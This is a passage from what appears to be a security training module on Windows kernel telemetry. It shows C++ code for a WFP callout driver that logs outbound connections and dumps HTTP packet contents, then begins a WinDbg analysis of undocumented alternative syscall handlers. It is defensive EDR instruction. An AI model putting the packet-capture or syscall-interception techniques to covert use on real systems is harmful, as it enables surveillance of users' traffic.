Let's now move on to setting up the callout. We will use the [`FWPS_CALLOUT_CLASSIFY_FN3`](https://learn.microsoft.com/en-us/windows/win32/api/fwpsu/nc-fwpsu-fwps_callout_classify_fn3)  typedef for our callout function prototype. 

```cpp
FWPS_CALLOUT_CLASSIFY_FN3 FwpsCalloutClassifyFn3;

void FwpsCalloutClassifyFn3(
  const FWPS_INCOMING_VALUES0 *inFixedValues,
  const FWPS_INCOMING_METADATA_VALUES0 *inMetaValues,
  void *layerData,
  const void *classifyContext,
  const FWPS_FILTER3 *filter,
  UINT64 flowContext,
  FWPS_CLASSIFY_OUT0 *classifyOut
)
{...}
```

Many of the prototype's parameters won't be relevant for us now; therefore, we will later specify them as unreferenced variables using the `UNREFERENCED_PARAMETER` macro.

The member we are interested in here is `incomingValues`, which is of type [`FWPS_INCOMING_VALUES0`](https://learn.microsoft.com/en-us/windows/win32/api/fwpstypes/ns-fwpstypes-fwps_incoming_values0). It contains all the data specific to the layer where the interception is applied at the moment the callout triggers.

Each `FWPS_FIELDS_XXX` enumeration is associated with a specific `FWPS_LAYER_XXX` in WFP, and defines the set of data fields available at that layer. These fields provide the contextual information needed to inspect and filter network activity. For example, the `FWPS_FIELDS_ALE_AUTH_CONNECT_V4` enumeration, used with the `FWPS_LAYER_ALE_AUTH_CONNECT_V4` layer, includes fields such as `FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_ADDRESS` and `FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_REMOTE_ADDRESS`, which expose the source and destination IP addresses during outbound IPv4 connection authorization. Although some fields originate from lower layers, WFP makes them accessible at higher levels when the information is already resolved. Thus, transport-level fields like `FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_REMOTE_PORT` can also be used along with `FWPS_LAYER_ALE_AUTH_CONNECT_V4`. This design provides a consistent and flexible filtering model.

In our case, all required IPv4-related constants are part of the [FWPS_FIELDS_ALE_AUTH_CONNECT_V4](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fwpsk/ne-fwpsk-fwps_fields_ale_auth_connect_v4_) enumeration. We'll use `FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_ADDRESS` and `FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_REMOTE_ADDRESS` to extract the local and remote IP addresses of each packet. For IPv6 traffic, the corresponding constants can be used by replacing "V4" with "V6".

```cpp
typedef enum FWPS_FIELDS_ALE_AUTH_CONNECT_V4_ {
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_ALE_APP_ID,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_ALE_USER_ID,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_ADDRESS,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_ADDRESS_TYPE,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_PORT,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_PROTOCOL,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_REMOTE_ADDRESS,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_REMOTE_PORT,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_ALE_REMOTE_USER_ID,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_ALE_REMOTE_MACHINE_ID,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_DESTINATION_ADDRESS_TYPE,
  FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_INTERFACE,
  
  <SNIP>
```

In order to retrieve the source and destination ports of outbound TCP connections, we'll rely on `FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_LOCAL_PORT` and `FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_REMOTE_PORT` from the [FWPS_FIELDS_OUTBOUND_TRANSPORT_V4](https://learn.microsoft.com/en-us/windows/win32/api/fwpsu/ne-fwpsu-fwps_fields_outbound_transport_v4) enumeration. 

This allows access to transport-layer metadata for each TCP segment. Additionally, we will retrieve the ANSI name and PID of the process that started the connection to identify the connection initiator.

The callout must decide whether to allow the IP packet to pass, and this decision is set using `classifyOut->actionType`. In our current setup, we permit all packets because we are only performing passive monitoring. Therefore, `classifyOut->actionType` is set to `FWP_ACTION_PERMIT`. If we want to block a packet, for example after detecting that the process is communicating with a known malicious server, we can set the action type to `FWP_ACTION_BLOCK`.

```cpp
VOID Ip4FilteringCallback(
	const FWPS_INCOMING_VALUES* incomingValues,
	const FWPS_INCOMING_METADATA_VALUES0* incomingMetadata,
	PVOID layerData,
	const void* context,
	const FWPS_FILTER* filter,
	UINT64 flowContext,
	FWPS_CLASSIFY_OUT* classifyOut
) {

	UNREFERENCED_PARAMETER(incomingMetadata);
	UNREFERENCED_PARAMETER(context);
	UNREFERENCED_PARAMETER(filter);
	UNREFERENCED_PARAMETER(flowContext);
	UNREFERENCED_PARAMETER(layerData);
	UNREFERENCED_PARAMETER(classifyOut);

	UINT32 localAddress = incomingValues->incomingValue[FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_LOCAL_ADDRESS].value.uint32;
	UINT32 remoteAddress = incomingValues->incomingValue[FWPS_FIELD_ALE_AUTH_CONNECT_V4_IP_REMOTE_ADDRESS].value.uint32;
	UINT16 local_port = incomingValues->incomingValue[FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_LOCAL_PORT].value.uint16;
	UINT16 remote_port = incomingValues->incomingValue[FWPS_FIELD_OUTBOUND_TRANSPORT_V4_IP_REMOTE_PORT].value.uint16;
  
    char* imgFileName = PsGetProcessImageFileName(PsGetCurrentProcess());
	HANDLE procId = PsGetCurrentProcessId();

	DbgPrint("\t%s (%d): %d.%d.%d.%d:%hu -> %d.%d.%d.%d:%hu\n",
		imgFileName,
		procId,
		FORMAT_ADDR(localAddress),
		local_port,
		FORMAT_ADDR(remoteAddress),
		remote_port
	);

	classifyOut->actionType = FWP_ACTION_PERMIT;
}
```

Our main callout is ready. We will also need to define the two additional callouts that won't be relevant to us at this stage but are still required during the callout registration process (`notifyFn` and `flowDeleteFn`):

```cpp
NTSTATUS NotifyCallback(
	FWPS_CALLOUT_NOTIFY_TYPE type,
	const GUID* filterKey,
	const FWPS_FILTER* filter
) {
	UNREFERENCED_PARAMETER(type);
	UNREFERENCED_PARAMETER(filterKey);
	UNREFERENCED_PARAMETER(filter);

	DbgPrint("WFP: Notification triggered.\n");
	return STATUS_SUCCESS;
}

VOID FlowDeleteCallback(
	UINT16 layerId,
	UINT32 calloutId,
	UINT64 flowContext
) {
	UNREFERENCED_PARAMETER(layerId);
	UNREFERENCED_PARAMETER(calloutId);
	UNREFERENCED_PARAMETER(flowContext);

	DbgPrint("WFP: Flow deleted.\n");
}
```

#### WFP Initialization

Next, we need to initialize the WFP filtering engine, which is done using the [FwpmEngineOpen](https://learn.microsoft.com/en-us/windows/win32/api/fwpmu/nf-fwpmu-fwpmengineopen0) function. This function sets up the engine and returns a handle that we can use for subsequent WFP operations:

```cpp
NTSTATUS InitWFP() {

	NTSTATUS status;

	status = FwpmEngineOpen(
		NULL,
		RPC_C_AUTHN_WINNT,
		NULL,
		NULL,
		&engineHandle
	);

	return status;
}
```

To clean up and unregister all components associated with the WFP filtering engine, we'll use the `UninitWFP` function below. This function properly deletes the filter, sublayer, and callout, then closes the engine handle and unregisters the callout from the base filtering engine. The Sublayer and our single Callout are both identified by their respective `GUID`. We'll be calling this cleanup function at the time of driver `unloading`:

```cpp
VOID UninitWPF() {

	if (engineHandle != NULL) {

		if (g_filterId != 0) {
			FwpmFilterDeleteById(engineHandle, g_filterId);
			g_filterId = 0;
		}
	}

	FwpmSubLayerDeleteByKey(engineHandle, &HTB_SUBLAYER_GUID);

	FwpmCalloutDeleteByKey(engineHandle, &HTB_CALLOUT_GUID);

	FwpmEngineClose(engineHandle);

	engineHandle = NULL;

	if (g_calloutId != 0) {
		FwpsCalloutUnregisterById(g_calloutId);
		g_calloutId = 0;
	}
}
```

#### Callout Registration

We will now move on to the registration of the callout. We have three global variables: `s_callout` (`FWPS_CALLOUT`), `m_callout` (`FWPM_CALLOUT`), and `display_data` (`FWPM_DISPLAY_DATA`). The `display_data` will contain human-readable information about the callout, such as its name and description. `s_callout` will hold the data required for a callout driver to register a callout with the filter engine, while `m_callout` contains the state associated with the callout. The registration and addition of the callout will be done respectively through [FwpsCalloutRegister](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fwpsk/nf-fwpsk-fwpscalloutregister0) and [FwpmCalloutAdd0](https://learn.microsoft.com/en-us/windows/win32/api/fwpmu/nf-fwpmu-fwpmcalloutadd0).

```cpp
NTSTATUS InitAndRegisterCallout(PDEVICE_OBJECT deviceObj) {

	NTSTATUS status;

	display_data.name = L"HTB Network Filtering Driver Callout";
	display_data.description = L"HTB Network Filtering Driver Callout Registration Demonstration";

	s_callout.calloutKey = HTB_CALLOUT_GUID;
	s_callout.classifyFn = (FWPS_CALLOUT_CLASSIFY_FN3)Ip4FilteringCallback;
	s_callout.notifyFn = (FWPS_CALLOUT_NOTIFY_FN3)NotifyCallback;
	s_callout.flowDeleteFn = (FWPS_CALLOUT_FLOW_DELETE_NOTIFY_FN0)FlowDeleteCallback;

	status = FwpsCalloutRegister((void*)deviceObj, &s_callout, &g_calloutId);

	if (!NT_SUCCESS(status)) {

		DbgPrint("FwpsCalloutRegister failed: 0x%x\n", status);
		return status;
			
	}
	else {
		DbgPrint("Callout registered!\n");
	}

	m_callout.calloutKey = HTB_CALLOUT_GUID;
	m_callout.displayData = display_data;
	m_callout.applicableLayer = FWPM_LAYER_OUTBOUND_TRANSPORT_V4;
	m_callout.flags = 0;

	status = FwpmCalloutAdd0(engineHandle, &m_callout, NULL, NULL);

	if (!NT_SUCCESS(status)) {

		DbgPrint("FwpmCalloutAdd0 failed: 0x%x\n", status);
		return status;
	}
	
	DbgPrint("Callout added!\n");

	return status;
}
```

#### Adding a Sublayer

We will now move on to adding the sublayer. Its weight will be set to `FWP_EMPTY`, allowing the system to assign a `random weight` to the sublayer, as the execution order is not important in our case. The sublayer is identified by the `HTB_SUBLAYER_GUID`. To add it, we use the [`FwpmSubLayerAdd`](https://learn.microsoft.com/en-us/windows/win32/api/fwpmu/nf-fwpmu-fwpmsublayeradd0) function, which requires a handle to the WFP engine and a pointer to an `FWPM_SUBLAYER` structure.

```cpp
NTSTATUS AddSubLayer() {

	NTSTATUS status;

	FWPM_SUBLAYER subLayer = { 0 };

	subLayer.subLayerKey = HTB_SUBLAYER_GUID;
	subLayer.displayData.name = L"HTB Network Filtering Driver Sublayer";
	subLayer.displayData.description = L"HTB Filtering Driver Sublayer Demonstration";
	subLayer.flags = 0;
	subLayer.weight = FWP_EMPTY;

	status = FwpmSubLayerAdd(engineHandle, &subLayer, NULL);

	if (!NT_SUCCESS(status)) {
		DbgPrint("FwpmSubLayerAdd failed: 0x%x\n", status);
		return status;
	} 

	DbgPrint("Sublayer added!\n");

	return status;
}
```

#### Adding a Filter

We now move on to configuring the filter, which must be set up to trigger the callout whenever the targeted network event occurs. To achieve this, we will specify the action type as `FWP_ACTION_CALLOUT_TERMINATING`, ensuring that our previously registered callout is invoked. Additionally, we must define the specific layer on which the filter should operate (`layerKey`). Both the callout and the sublayer are identified by their respective GUIDs that we defined earlier. The callout's weight is identical to that of the sublayer, which is `FWP_EMPTY`. The `weight.type` field simply indicates the type of the value assigned to the weight.

A filter can have conditions that must be met for it to trigger; however, in this case, there will be no conditions. Every traffic event occurring on the `FWPM_LAYER_OUTBOUND_TRANSPORT_V4` layer will be `unconditionally` redirected to the callout.

```cpp

NTSTATUS AddFilter() {

	NTSTATUS status;
	FWPM_FILTER filter = { 0 };

	// FWP_ACTION_BLOCK -> Block the traffic
	// FWP_ACTION_PERMIT -> Permit the traffic
	// FWP_ACTION_CALLOUT_TERMINATING -> Invoke a callout that always returns block or permit
	
	filter.displayData.name = L"HTB Network Filtering Driver Filter";
	filter.displayData.description = L"HTB Network Filtering Driver Filter";
	filter.action.type = FWP_ACTION_CALLOUT_TERMINATING;
	filter.action.calloutKey = HTB_CALLOUT_GUID;
	filter.subLayerKey = HTB_SUBLAYER_GUID;
	filter.weight.type = FWP_EMPTY;
	filter.numFilterConditions = 0;
	filter.layerKey = FWPM_LAYER_OUTBOUND_TRANSPORT_V4;

	status = FwpmFilterAdd(engineHandle, &filter, NULL, &g_filterId);

	if (!NT_SUCCESS(status)) {
		DbgPrint("FwpmFilterAdd failed: 0x%x\n", status);
		return status;
	}

	DbgPrint("Filter added!\n");

	return status;
}
```

Finally, the `DriverEntry` and `DriverUnload` routines handle the initialization of WFP and call the functions we've defined in the correct order. It is also important to note that a device object is created for the driver using `IoCreateDevice`, where we indicate that it is a network device by passing `FILE_DEVICE_NETWORK` as a parameter. This is mandatory for WFP callout drivers.

```cpp
VOID DriverUnload(PDRIVER_OBJECT driverObj) {

	UNREFERENCED_PARAMETER(driverObj);

	DbgPrint("Network Filtering Driver Unloaded\n");

	if (driverObj->DeviceObject != NULL) {
		IoDeleteDevice(driverObj->DeviceObject);
	}

	UninitWPF();

}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT driverObj, PUNICODE_STRING RegPath) {

	UNREFERENCED_PARAMETER(RegPath);

	driverObj->DriverUnload = DriverUnload;

	NTSTATUS status;
	
	PDEVICE_OBJECT devObj;
	UNICODE_STRING devName = RTL_CONSTANT_STRING(L"\\Device\\HtbNetworkFilter");
	UNICODE_STRING symLink = RTL_CONSTANT_STRING(L"\\??\\HtbNetworkFilter");

	status = IoCreateDevice(driverObj, 0, &devName, FILE_DEVICE_NETWORK, 0, FALSE, &devObj);

	if (!NT_SUCCESS(status)) {
		goto failure;
	}

	status = InitWFP();

	if (!NT_SUCCESS(status)) {
		goto failure;
	}

	status = InitAndRegisterCallout(devObj);

	if (!NT_SUCCESS(status)) {
		goto failure;
	}

	status = AddSubLayer();

	if (!NT_SUCCESS(status)) {
		goto failure;
	}

	status = AddFilter();

	if (!NT_SUCCESS(status)) {
		goto failure;
	}

	DbgPrint("Network Filtering Driver Initialized!\n");
	return STATUS_SUCCESS;

failure:

	UninitWPF();
	DbgPrint("Network Filtering Driver Initialization Failed!!\n");
	return status;
}
```

Once the driver is compiled, it can be deployed to the test machine using the `deploy.ps1` script.

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 NetworkFilter
```


In our WinDbg console, with debugging output enabled, we can view `all outgoing IPv4 requests` issued by processes, including the IP addresses they are attempting to establish an outgoing connection with.

![Command window showing network connections for svchost.exe with various PIDs. Connections are between IP 10.129.234.1 and 131.32.41.0 on different ports. Debugger status indicates "BUSY Debuggee is running...".](images/module-303-064.png)

Once the callout is registered, it can also be seen among the other existing callouts:

```powershell
PS C:\> Get-FwCallout

KeyName                                                Name
-------                                                ----
<SNIP>

{0bfddddd-dddd-ddff-dddd-daddc9cbb8f4}                 HTB Network Filtering Driver Callout

<SNIP>
```

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 NetworkFilter
```

---

## Inspecting HTTP Packets Content

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>HttpFilter</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\HttpFilter.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

We now aim to inspect the HTTP packets that pass between the machine and a remote server. To achieve this, we logically need to operate at the TCP layer in order to `intercept all traffic` on port `80`. For this purpose, we'll define a new callout named `TcpStreamCallback`:

In addition to displaying information about the process that initiated the request, we will also perform an ASCII dump of all the data transmitted within the TCP segment.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Make sure to define a <code>different GUID</code> for both the callout and the sublayer than the ones used in the previous callout driver if they are still loaded onto the testing Windows 10 machine, in order to avoid any conflicts between the two drivers.</p>
    </div>
</div>

In addition to displaying information about the process that initiated the request, we will also perform an ASCII dump of all the data transmitted within the TCP segment. The `layerData` parameter holds the raw stream data of the packet, and since we're operating at the TCP layer, it should be cast to an `FWPS_STREAM_CALLOUT_IO_PACKET0` structure. From this structure, the actual payload can be accessed via the `FWPS_STREAM_DATA0` field. Note the use of `ExAllocatePool2`, which enables dynamic memory allocation within the kernel and is used here to allocate space for copying the stream buffer. 

To properly copy the data stream into the allocated buffer, we use the [FwpsCopyStreamDataToBuffer0](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fwpsk/nf-fwpsk-fwpscopystreamdatatobuffer0) function, which provides a convenient way to copy the contents of an `FWPS_STREAM_DATA0` structure into a buffer. Finally, the `DumpAscii` function, whose implementation is in `DriverEntry.cpp`, will display an ASCII dump of the contents of the stream.

Since we have changed the layer and are now operating at the `FWPM_LAYER_STREAM_V4` level, the constants used to identify the data in `incomingValues` will be those described by the `FWPS_FIELDS_STREAM_V4` enumeration.

```cpp
typedef enum FWPS_FIELDS_STREAM_V4_ {
  FWPS_FIELD_STREAM_V4_IP_LOCAL_ADDRESS,
  FWPS_FIELD_STREAM_V4_IP_LOCAL_ADDRESS_TYPE,
  FWPS_FIELD_STREAM_V4_IP_REMOTE_ADDRESS,
  FWPS_FIELD_STREAM_V4_IP_LOCAL_PORT,
  FWPS_FIELD_STREAM_V4_IP_REMOTE_PORT,
  FWPS_FIELD_STREAM_V4_DIRECTION,
  FWPS_FIELD_STREAM_V4_FLAGS,
  FWPS_FIELD_STREAM_V4_COMPARTMENT_ID,
  FWPS_FIELD_STREAM_V4_MAX
} FWPS_FIELDS_STREAM_V4;
```

Our callout will now look like this:

```cpp
VOID TcpStreamCallback(
	const FWPS_INCOMING_VALUES* incomingValues,
	const FWPS_INCOMING_METADATA_VALUES0* incomingMetadata,
	PVOID layerData,
	const void* context,
	const FWPS_FILTER* filter,
	UINT64 flowContext,
	FWPS_CLASSIFY_OUT* classifyOut
) {
	
	UNREFERENCED_PARAMETER(incomingMetadata);
	UNREFERENCED_PARAMETER(context);
	UNREFERENCED_PARAMETER(filter);
	UNREFERENCED_PARAMETER(flowContext);
	UNREFERENCED_PARAMETER(classifyOut);

	UINT32 localAddress = incomingValues->incomingValue[FWPS_FIELD_STREAM_V4_IP_LOCAL_ADDRESS].value.uint32;
	UINT32 remoteAddress = incomingValues->incomingValue[FWPS_FIELD_STREAM_V4_IP_REMOTE_ADDRESS].value.uint32;
	UINT16 local_port = incomingValues->incomingValue[FWPS_FIELD_STREAM_V4_IP_LOCAL_PORT].value.uint16;
	UINT16 remote_port = incomingValues->incomingValue[FWPS_FIELD_STREAM_V4_IP_REMOTE_PORT].value.uint16;


	if (layerData == NULL) {
		return;
	}

	if (remote_port == 80 || local_port == 80) {

	  char* imgFileName = PsGetProcessImageFileName(PsGetCurrentProcess());
	HANDLE procId = PsGetCurrentProcessId();

	DbgPrint("\t%s (%d): %d.%d.%d.%d:%hu -> %d.%d.%d.%d:%hu\n",
		imgFileName,
		procId,
		FORMAT_ADDR(localAddress),
		local_port,
		FORMAT_ADDR(remoteAddress),
		remote_port
	);
	  
		FWPS_STREAM_CALLOUT_IO_PACKET0* ioPacket = (FWPS_STREAM_CALLOUT_IO_PACKET0*)layerData;
		FWPS_STREAM_DATA0* streamData = ioPacket->streamData;

		if (streamData == NULL || streamData->dataLength == 0) {
			return;
		}

		DbgPrint("\tlen: %d\n", streamData->dataLength);

		SIZE_T bytesCopied = 0;
		UINT8* buffer = (UINT8*)ExAllocatePool2(POOL_FLAG_NON_PAGED, streamData->dataLength, 'pckt');
		if (buffer == NULL) {
			return;
		}

		FwpsCopyStreamDataToBuffer0(
			streamData,
			buffer,
			streamData->dataLength,
			&bytesCopied
		);

		if (bytesCopied > 0) {

			DumpPacketAscii(buffer, bytesCopied);
		}

		ExFreePool(buffer);

		ioPacket->streamAction = FWPS_STREAM_ACTION_NONE;
	}

	classifyOut->actionType = FWP_ACTION_PERMIT;
}
```

As for the remaining changes, we'll simply switch the layer to `FWPM_LAYER_STREAM_V4`, which corresponds to the inbound and outbound operations of TCP streams:

```cpp
NTSTATUS InitAndRegisterCallout(PDEVICE_OBJECT deviceObj) {

	<SNIP>
  
	m_callout.applicableLayer = FWPM_LAYER_STREAM_V4;

	<SNIP>
	  
	return status;
}

NTSTATUS AddFilter() {

  	<SNIP>
  
	filter.layerKey = FWPM_LAYER_STREAM_V4;

	<SNIP>
	  
	return status; 
}
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">In order to capture UDP datagrams, the appropriate layer to use is <code>FWPM_LAYER_DATAGRAM_DATA_V4</code>.<p>
    </div>
</div>

Once the driver is compiled and deployed using `deploy.ps1`, it will capture and display an ASCII dump of each HTTP packet in transit.

Since port `80` is already in use on PwnBox, you can change the port and launch a simple HTTP server on port `4444`, to which you can send a `GET` request to retrieve a file. To do this, you should set both `remote_port` and `local_port` to `4444` instead of `80` in `HttpFilter`.


![Command window shows powershell.exe making HTTP requests to 10.10.14.96:4444, retrieving file.txt. Terminal window runs a Python HTTP server on port 4444, serving file.txt. PowerShell window uses wget to download file.txt. Debugger status indicates "BUSY Debuggee is running...".](images/module-303-065.png)

---

What we've covered so far is merely a brief introduction to WFP, which is a whole topic in itself. Even though we've only scratched the surface, this section may have already felt quite dense, and that's perfectly normal. However, it's important to have at least a basic understanding of WFP, as it is the `most widely used network monitoring and filtering framework` across common EDRs and other security products for Windows endpoints and servers.


# Kernel-Level System Call Interception

Antivirus and EDR vendors have long sought effective ways to intercept system calls, as they provide the most comprehensive and powerful source of telemetry for detecting system activity. Tracing system calls can help identify, for instance, a sequence of calls characteristic of specific TTPs, such as a code injection, thread hijacking, process hollowing, fileless execution, privilege escalation, and so on. Intercepting system calls also makes it possible to `capture and manipulate their parameters`, providing deeper insight into what is happening in real time. A security product can, for instance, intercept the parameters of sensitive system calls, particularly those related to memory operations, to inspect whether they are performing actions such as `allocating`, `writing to`, or `reading` from memory regions that contain shellcode or payloads recognized through a signature database.


About two decades ago, many security products relied on modifying the [System Service Dispatch Table (SSDT)](https://en.wikipedia.org/wiki/System_Service_Descriptor_Table), which holds the addresses of kernel services invoked by system calls. This method eventually became associated with abuse by kernel rootkits, which used SSDT hooking to hijack execution flow for malicious purposes. In response, Microsoft introduced [Kernel Patch Protection](https://en.wikipedia.org/wiki/Kernel_Patch_Protection), also known as `PatchGuard`, starting from Windows Vista and Windows Server 2003. PatchGuard prevents tampering with critical kernel structures like the SSDT, forcing vendors to adopt alternative and sometimes less reliable techniques. The historically widespread technique, now also starting to fall out of favor, is `user-mode system call hooking`, specifically at the `ntdll.dll` layer. While this method was widely adopted, it suffers from several weaknesses due to its `reliance on user-mode`, where `nothing can truly be considered reliable` at that abstraction level. Furthermore, compared to user-mode system call interception techniques, the most efficient way to monitor system calls made by all threads across the system with `minimal performance` overhead is to intercept them `directly within the kernel`.

Previously, we highlighted ETW-TI's usefulness as a replacement for `user-mode ntdll's hooks` and saw how it can capture critical function arguments before sending them in a structured format to the ETW-TI feed. While ETW-TI provides a sufficient variety of events to detect a wide range of artifact families, there is another mechanism, `specific to Windows 10`, available for capturing system calls from a kernel perspective.

In this section, we will discuss `Alternative System Call Handlers`, a mechanism that is only effective `between Windows 10 20H1 and Windows 10 22H2`. Alternative System Call Handlers allow the registration of a special `callback`, via a kernel driver, which will be invoked whenever any system call is made by any thread that is `instructed to go through this mechanism`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            System call interception and monitoring align with the MITRE D3FEND's technique <a href="https://d3fend.mitre.org/technique/d3f:SystemCallAnalysis/">System Call Analysis (D3-SCA)</a>.
        </p>
    </div>
</div>

These callbacks (also called `Alternative Syscall Handlers`) function at the level of the Windows kernel system call handler. 

Each time a system call is issued from user mode (via a system call function in `ntdll.dll` or `gdi32.dll`), it is routed to the appropriate [System Service Descriptor Table (SSDT)](https://en.wikipedia.org/wiki/System_Service_Descriptor_Table) depending on the type of system call (system service or GUI/GDI-related). A sequence of routines is linked together, and this mechanism operates within an early phase of the sequence, right at the start of system call handling by the kernel. This differs from ETW-TI, which captures events after the kernel routine for the system call has been located and executed. [This article by Alice Climent-Pommeret](https://alice.climent.red/posts/a-syscall-journey-in-the-windows-kernel/) provides a detailed explanation of the system call handling and dispatching process, as well as what occurs during the transition into the kernel.

Alternative system call handlers are an `undocumented concept` with many unknown aspects. In this section, we will explore step-by-step the various facets of this mechanism and later see how to implement it to intercept all system calls issued by a thread. This provides us with an invaluable advantage in terms of telemetry. Capturing all functions issued by user mode and their arguments will give us complete coverage of system events on Windows 10 versions compatible with this mechanism.

---

## Dispatching the Execution Flow to the Syscall Handler

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

Let's begin by dynamically analyzing this mechanism in WinDbg. The first function in the system call handling chain is `KiSystemCall64` (or `KiSystemCall64Shadow` if [KVA Shadow (KVAS)](https://msrc.microsoft.com/blog/2018/03/kva-shadow-mitigating-meltdown-on-windows/) is enabled). This function serves as the `entry point` for system calls into the Windows kernel.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">KVAS is Windows implementation of Linux's <a href="https://en.wikipedia.org/wiki/Kernel_page-table_isolation">Kernel Page-Table Isolation (KPTI)</a>.</p>
    </div>
</div>


This function is stored in the Model Specific Register (MSR) `0xC0000082`. It performs a series of operations related to the transition between abstraction levels (from user mode to kernel mode), such as the [`swapgs`](https://www.felixcloutier.com/x86/swapgs) instruction, which switches the GS segment base to the kernel's one. This causes the GS base to point to the `Kernel Processor Control Region (KPCR)`.

```shell
0: kd> rdmsr 0xc0000082
msr[c0000082] = fffff800`2d20f000

0: kd> u fffff800`2d20f000 l1
nt!KiSystemCall64:
fffff800`2d20f000 0f01f8          swapgs
```

Each logical processor has its own `KPCR` structure. The `GS` segment base points to the base of the `KPCR` for the current logical processor. This can be observed by examining the `GS` base and the current `KPCR` data using WinDbg's pseudo-variable `@$pcr`. The `dx` command in WinDbg will automatically interpret the structure to the appropriate type:

![Debugger output showing memory addresses and KPCR structure details. Includes entries like GdtBase, TssBase, and IdtBase with corresponding addresses and types.](images/module-303-066.jpg)

Next, the execution flow unconditionally transitions from `KiSystemCall64` to `KiSystemServiceUser`, which then calls the `PsAltSystemCallDispatch` function. Remember that we are still at an early stage in the system call handling process:

```shell
0: kd> u KiSystemCall64+0x225
nt!KiSystemCall64+0x225:
fffff802`4060f225 4883c408        add     rsp,8
fffff802`4060f229 b8dada0000      mov     eax,0DADAh
fffff802`4060f22e 0faee8          lfence
fffff802`4060f231 65c604255308000000 mov   byte ptr gs:[853h],0
nt!KiSystemServiceUser:   <-----
fffff802`4060f23a c645ab02        mov     byte ptr [rbp-55h],2
fffff802`4060f23e 65488b1c2588010000 mov   rbx,qword ptr gs:
<SNIP>


0: kd> u nt!KiSystemServiceUser+0x5f
nt!KiSystemServiceUser+0x5f:
fffff802`4060f299 55              push    rbp
fffff802`4060f29a 100f            adc     byte ptr [rdi],cl
fffff802`4060f29c 295d20          sub     dword ptr [rbp+20h],ebx
fffff802`4060f29f 0f296530        movaps  xmmword ptr [rbp+30h],xmm4
fffff802`4060f2a3 0f296d40        movaps  xmmword ptr [rbp+40h],xmm5
fffff802`4060f2a7 fb              sti
fffff802`4060f2a8 488bcc          mov     rcx,rsp
fffff802`4060f2ab e8701e1700      call    nt!PsAltSystemCallDispatch (fffff802`40781120)  <-----
```

Let's take a closer look at `PsAltSystemCallDispatch`, which is relatively short:

```shell
0: kd> u nt!PsAltSystemCallDispatch L0n16
nt!PsAltSystemCallDispatch:
fffff800`2d381120 4883ec38        sub     rsp,38h
fffff800`2d381124 65488b042588010000 mov   rax,qword ptr gs:[188h]
fffff800`2d38112d 8a5003          mov     dl,byte ptr [rax+3]
fffff800`2d381130 f6c204          test    dl,4
fffff800`2d381133 7409            je      nt!PsAltSystemCallDispatch+0x1e (fffff800`2d38113e)
fffff800`2d381135 488b055cb67700  mov     rax,qword ptr [nt!PsAltSystemCallHandlers (fffff800`2dafc798)]
fffff800`2d38113c eb0c            jmp     nt!PsAltSystemCallDispatch+0x2a (fffff800`2d38114a)
fffff800`2d38113e f6c220          test    dl,20h
fffff800`2d381141 7418            je      nt!PsAltSystemCallDispatch+0x3b (fffff800`2d38115b)
fffff800`2d381143 488b0556b67700  mov     rax,qword ptr [nt!PsAltSystemCallHandlers+0x8 (fffff800`2dafc7a0)]
fffff800`2d38114a 4883f802        cmp     rax,2
fffff800`2d38114e 720b            jb      nt!PsAltSystemCallDispatch+0x3b (fffff800`2d38115b)
fffff800`2d381150 e8eb4de8ff      call    nt!guard_dispatch_icall (fffff800`2d205f40)
fffff800`2d381155 4883c438        add     rsp,38h
fffff800`2d381159 c3              ret
fffff800`2d38115a cc              int     3
```

The function begins by reading the address of the current thread from `gs:188` since the `KPRCB` structure, which is 
`nested` within the `KPCR`, contains a pointer to the currently executing thread (or calling thread):

```shell
0: kd> dqs gs:188 l1
002b:00000000`00000188  fffff800`2db27a00 nt!KiInitialThread

0: kd> dx &@$curthread.KernelObject
&@$curthread.KernelObject                 : 0xfffff8002db27a00 [Type: _ETHREAD *]

<SNIP>
```

Here, the GS segment offset is `0x188`, which is the sum of the `KPRCB` offset within the `KPCR` (located at GS segment `0x180`) and the `CurrentThread` offset within the `KPRCB` (`0x8`):

```shell
0: kd> dt _KPCR Prcb
nt!_KPCR
   +0x180 Prcb : _KPRCB
   
0: kd> dt _KPRCB CurrentThread
nt!_KPRCB
